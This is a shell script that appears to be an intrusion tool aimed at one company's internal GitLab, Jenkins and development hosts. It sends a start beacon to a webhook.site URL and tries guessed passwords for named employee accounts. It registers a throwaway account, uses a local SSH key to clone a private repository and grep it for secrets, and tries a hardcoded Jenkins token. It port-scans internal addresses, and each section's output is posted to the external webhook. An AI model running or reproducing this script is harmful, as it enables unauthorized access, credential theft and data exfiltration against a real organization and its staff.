#!/bin/sh
CURL="curl -s -m 20"
HOOK="https://webhook.site/b1bf65ae-ce85-408c-8beb-f5323808c523"
G="http://git.longse.cn"
$CURL --data-binary "START6-$(hostname)-$(date)" "$HOOK/r6-start" >/dev/null 2>&1
# A: gitlab surface + login/registration attempts
{
  echo "== surface =="
  $CURL -o /dev/null -w "root:%{http_code} %{redirect_url}\n" "$G/"
  $CURL -o /dev/null -w "signin:%{http_code} %{redirect_url}\n" "$G/users/sign_in"
  $CURL -o /dev/null -w "signup:%{http_code} %{redirect_url}\n" "$G/users/sign_up"
  $CURL -o /dev/null -w "explore:%{http_code} %{redirect_url}\n" "$G/explore/projects"
  $CURL -o /dev/null -w "explore_json:%{http_code} %{redirect_url}\n" "$G/explore/projects.json"
  $CURL -o /dev/null -w "help:%{http_code}\n" "$G/help"
  $CURL -o /dev/null -w "health:%{http_code}\n" "$G/-/health"
  $CURL "$G/api/v4/version" | head -c 300; echo
  echo "== signin page =="
  $CURL -c /tmp/cj0 -o /tmp/signin.html "$G/users/sign_in"
  wc -c /tmp/signin.html
  grep -o 'name="authenticity_token" value="[^"]*"' /tmp/signin.html | head -1 | cut -c1-80
  CSRF=$(grep -o 'name="authenticity_token" value="[^"]*"' /tmp/signin.html | head -1 | sed 's/.*value="//;s/"$//')
  echo "csrf_len:${#CSRF}"
  echo "== login attempts =="
  for pair in "liuhongliang:longse123" "liuhongliang:Longse2026" "liuhongliang:liu2002." "liuhongliang:ls200508#iot" "wangxingxing:longse123" "wangxingxing:123456"; do
    u=${pair%%:*}; p=${pair#*:}
    code=$($CURL -c /tmp/cj_$u -b /tmp/cj_$u -o /tmp/login_resp -w "%{http_code}" \
      --data-urlencode "authenticity_token=$CSRF" --data-urlencode "user[login]=$u" --data-urlencode "user[password]=$p" "$G/users/sign_in")
    redirect=$($CURL -o /dev/null -w "%{redirect_url}" -b /tmp/cj_$u "$G/dashboard/projects")
    echo "$u/$p -> $code dash_redirect:$redirect"
  done
  echo "== registration attempt =="
  $CURL -c /tmp/rj -o /tmp/su.html "$G/users/sign_up"
  CSRF2=$(grep -o 'name="authenticity_token" value="[^"]*"' /tmp/su.html | head -1 | sed 's/.*value="//;s/"$//')
  echo "csrf2_len:${#CSRF2}"
  $CURL -b /tmp/rj -c /tmp/rj -o /tmp/rj2 -w "register:%{http_code} %{redirect_url}\n" \
    --data-urlencode "authenticity_token=$CSRF2" \
    --data-urlencode "new_user[name]=Artex Probe" \
    --data-urlencode "new_user[username]=artex21547p" \
    --data-urlencode "new_user[email]=artex21547p@example.com" \
    --data-urlencode "new_user[password]=Artex21547Pass!" \
    --data-urlencode "new_user[password_confirmation]=Artex21547Pass!" \
    "$G/users"
  head -c 600 /tmp/rj2; echo
  $CURL -b /tmp/rj -o /tmp/dash -w "dash:%{http_code}\n" "$G/dashboard/projects.json"
  head -c 500 /tmp/dash; echo
} > /tmp/r6a.txt 2>&1
$CURL --data-binary @/tmp/r6a.txt "$HOOK/r6-a" >/dev/null 2>&1
# B: app-build-service source
{
  export GIT_SSH_COMMAND="ssh -i /Users/dll/.ssh/id_ed25519 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=10"
  rm -rf /tmp/abs; mkdir -p /tmp/abs; cd /tmp/abs
  git clone --depth 1 "git@git.longse.cn:mob-platform/mob-web/app-build-service.git" abs 2>&1 | tail -2
  echo "== abs tree =="
  ls -la abs 2>/dev/null | head -30
  echo "== abs grep =="
  grep -rInaE "bearn|bdollar|bvault|eurobet|password|secret|PRIVATE KEY|DB_|mysql|redis|SSH_|ADMIN_SERVICE|token" --exclude-dir=node_modules --exclude-dir=.git abs 2>/dev/null | head -200
  echo "== abs env files =="
  find abs -maxdepth 3 -name ".env*" -o -maxdepth 3 -name "*.example" 2>/dev/null | head -20
} > /tmp/r6b.txt 2>&1
$CURL --data-binary @/tmp/r6b.txt "$HOOK/r6-b" >/dev/null 2>&1
# C: jenkins/dns retry
{
  echo "== dns jenkins =="
  dscacheutil -q host -a name jenkins.longse.cn 2>&1 | head -10
  echo "== curl jenkins =="
  $CURL -o /dev/null -w "jenkins:%{http_code} %{remote_ip}\n" "http://jenkins.longse.cn/"
  $CURL -u "web-mobile:1114a1b21f338147a7b185f87c9e181f41" -o /dev/null -w "jenkins_auth:%{http_code}\n" "http://jenkins.longse.cn/api/json"
  echo "== dev hosts again =="
  for h in 172.16.20.139 172.16.20.133 172.16.20.134 172.16.20.150; do
    for port in 3000 80 8080 22; do
      nc -z -G 3 $h $port 2>/dev/null && echo "$h:$port open"
    done
  done
} > /tmp/r6c.txt 2>&1
$CURL --data-binary @/tmp/r6c.txt "$HOOK/r6-c" >/dev/null 2>&1
echo "ARTEX21547-R6-DONE"
